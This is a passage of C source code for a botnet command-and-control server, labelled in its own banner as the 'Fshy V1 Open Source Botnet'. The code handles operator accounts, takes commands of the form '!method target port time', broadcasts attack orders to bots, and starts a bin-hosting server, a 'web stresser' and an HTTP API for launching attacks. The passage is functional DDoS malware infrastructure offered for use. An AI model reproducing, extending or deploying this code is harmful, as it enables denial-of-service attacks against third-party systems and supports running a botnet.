                        send_msg(sock, GREEN " [ + ] " WHITE "User " CYAN "%s" WHITE " added (Rank: %d)\r\n" RESET, nu, atoi(nr));
                    }
                } else {
                    send_msg(sock, YELLOW " Usage: " WHITE "adduser [u] [p] [days] [time] [cons] [rank]\r\n" RESET);
                }
            }
        }
        else if (strncmp(buf, "removeuser ", 11) == 0) {
            if (rank < 2) {
                send_msg(sock, RED " [ ! ] " WHITE "Admin privileges required.\r\n" RESET);
            } else {
                char *target = strtok(buf + 11, " \r\n");
                if (target) {
                    FILE *f = fopen("db.json", "r");
                    FILE *temp = fopen("db.tmp", "w");
                    if (f && temp) {
                        char line[512];
                        int found = 0;
                        while (fgets(line, sizeof(line), f)) {
                            if (strncmp(line, target, strlen(target)) == 0 && line[strlen(target)] == ':') {
                                found = 1; continue;
                            }
                            fprintf(temp, "%s", line);
                        }
                        fclose(f); fclose(temp);
                        remove("db.json"); rename("db.tmp", "db.json");
                        if (found) send_msg(sock, GREEN " [ - ] " WHITE "User " CYAN "%s" WHITE " removed.\r\n" RESET, target);
                        else send_msg(sock, YELLOW " [ ! ] " WHITE "User not found.\r\n" RESET);
                    }
                }
            }
        } 
        else if (strcmp(buf, "removeall") == 0) {
            if (rank < 2) {
                send_msg(sock, RED " [ ! ] " WHITE "Admin privileges required.\r\n" RESET);
            } else {
                fclose(fopen("db.json", "w"));
                send_msg(sock, RED " [ ! ] " WHITE "Database wiped successfully.\r\n" RESET);
            }
        }
        else if (buf[0] == '!' || strcmp(buf, "stop") == 0) {
            if (strcmp(buf, "stop") == 0 || strcmp(buf, "!stop") == 0) {
                if (rank < 2) {
                    send_msg(sock, RED " [ ! ] " WHITE "Error: Admin privileges required to use STOP.\r\n" RESET);
                } else {
                    broadcast_attack("!stop", user);
                    send_msg(sock, RED "\r\n [ ! ] ATTACKS STOPPED: All active attacks terminated by Owner.\r\n\r\n" RESET);
                }
            } 
            else {
                int running = 0;
                for(int i=0; i<MAX_ONGOING; i++) if(ongoing[i].active && strcmp(ongoing[i].user, user) == 0) running++;

                char tmp[1024]; strcpy(tmp, buf);
                char *method = strtok(tmp, " ");
                char *target = strtok(NULL, " ");
                char *port   = strtok(NULL, " ");
                char *t_str  = strtok(NULL, " ");
                int req_t = t_str ? atoi(t_str) : 0;

                if (attacks_enabled == 0 && rank < 2) {
                    send_msg(sock, RED " [ ! ] Error: Global attacks are currently DISABLED by Admin.\r\n" RESET);
                } else if (running >= p_cons) {
                    send_msg(sock, RED " [ ! ] Error: Max concurrents reached (%d/%d).\r\n" RESET, running, p_cons);
                } else if (req_t > p_time) {
                    send_msg(sock, RED " [ ! ] Error: Max time is %d seconds.\r\n" RESET, p_time);
                } else if (!target || !port || req_t <= 0) {
                    send_msg(sock, YELLOW " Usage: " WHITE "!method [target] [port] [time]\r\n" RESET);
                } 
                else if (rank < 2 && is_blacklisted(target)) {
                    send_msg(sock, RED " [ ! ] Error: Target IP/Range is blacklisted.\r\n" RESET);
                } 
                else {
                    broadcast_attack(buf, user);
                    
                    send_msg(sock, "\033[2J\033[H\r\n");
                    send_msg(sock, CYAN "  ╔══════════════════════════════════════════════════\r\n");
                    send_msg(sock, CYAN "  ║ " GREEN "         ATTACK SUCCESSFULLY SENT           " RESET "\r\n");
                    send_msg(sock, CYAN "  ╠══════════════════════════════════════════════════\r\n");
                    
                    send_msg(sock, CYAN "  ║ " WHITE " Target   : " YELLOW "%s" RESET "\r\n", target);

                    send_msg(sock, CYAN "  ║ " WHITE " Port     : " YELLOW "%s" RESET "\r\n", port);

                    send_msg(sock, CYAN "  ║ " WHITE " Duration : " YELLOW "%d seconds" RESET "\r\n", req_t);

                    send_msg(sock, CYAN "  ║ " WHITE " Method   : " YELLOW "%s" RESET "\r\n", method);

                    send_msg(sock, CYAN "  ╠══════════════════════════════════════════════════\r\n");
                    
                    send_msg(sock, CYAN "  ║ " WHITE " Status   : " GREEN "RUNNING " WHITE "| Slot: " GREEN "%d/%d" RESET "\r\n", running + 1, p_cons);

                    send_msg(sock, CYAN "  ╚══════════════════════════════════════════════════\r\n\r\n" RESET);
                }
            }
        }
        else if (strcmp(buf, "exit") == 0 || strcmp(buf, "logout") == 0) {
            break;
        }
    } 
    
cleanup:
    if (is_authenticated) {
        pthread_mutex_lock(&user_lock);
        if (active_users > 0) active_users--;
        pthread_mutex_unlock(&user_lock);
    }
silent_exit:
    close(sock);
    free(arg);
    return NULL;
}


int main() {
    setup_signals();
    int srv_fd, opt = 1; 
    struct sockaddr_in addr; 
    pthread_t tid;

    srv_fd = socket(AF_INET, SOCK_STREAM, 0);
    setsockopt(srv_fd, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    
    addr.sin_family = AF_INET; 
    addr.sin_addr.s_addr = INADDR_ANY; 
    addr.sin_port = htons(PORT);

    if(bind(srv_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        printf("[!] Bind failed on port %d.\n", PORT);
        return 1;
    }
    listen(srv_fd, 250);

    start_bins(); 
    start_webstresser(); 

    pthread_create(&tid, NULL, api_handler, NULL);
    pthread_detach(tid);
    
    printf("---------------------- Fshy CnC Status ----------------------\n");
    printf("[ ! ] Fshy V1 Open Source Botnet By CarpLover\n");
    printf("[ ! ] FSHY CNC Online on %s:%d\n", IPADDR, PORT);
    printf("[ ! ] FSHY API Online on %d\n", API_PORT);
    printf("[ ! ] FSHY Web Stresser Online on %d\n", WEBSTRESS_PORT);
    printf("---------------------- bins and shit ------------------------\n");
    printf("[ ! ] BINS HTTP Online on port 80\n");
    printf("[ ! ] HOST: %s | PORT: %d\n", IPADDR, API_PORT);
    printf("[ ! ] API: http://%s:%d/?user=[USER]&key=[PASS]&host=[IP]&port=[PORT]&time=[TIME]&method=[METHOD]\n", IPADDR, API_PORT);
    printf("-------------------------------------------------------------\n");

    while(1) {
        struct sockaddr_in cli_addr;
        socklen_t cli_len = sizeof(cli_addr);
        int cli_fd = accept(srv_fd, (struct sockaddr *)&cli_addr, &cli_len);
        
        if (cli_fd >= 0) {
            int *ns1 = malloc(sizeof(int)); 
            *ns1 = cli_fd;

            pthread_create(&tid, NULL, handle_client, ns1);
            pthread_detach(tid);
        }
    }
    return 0;
}
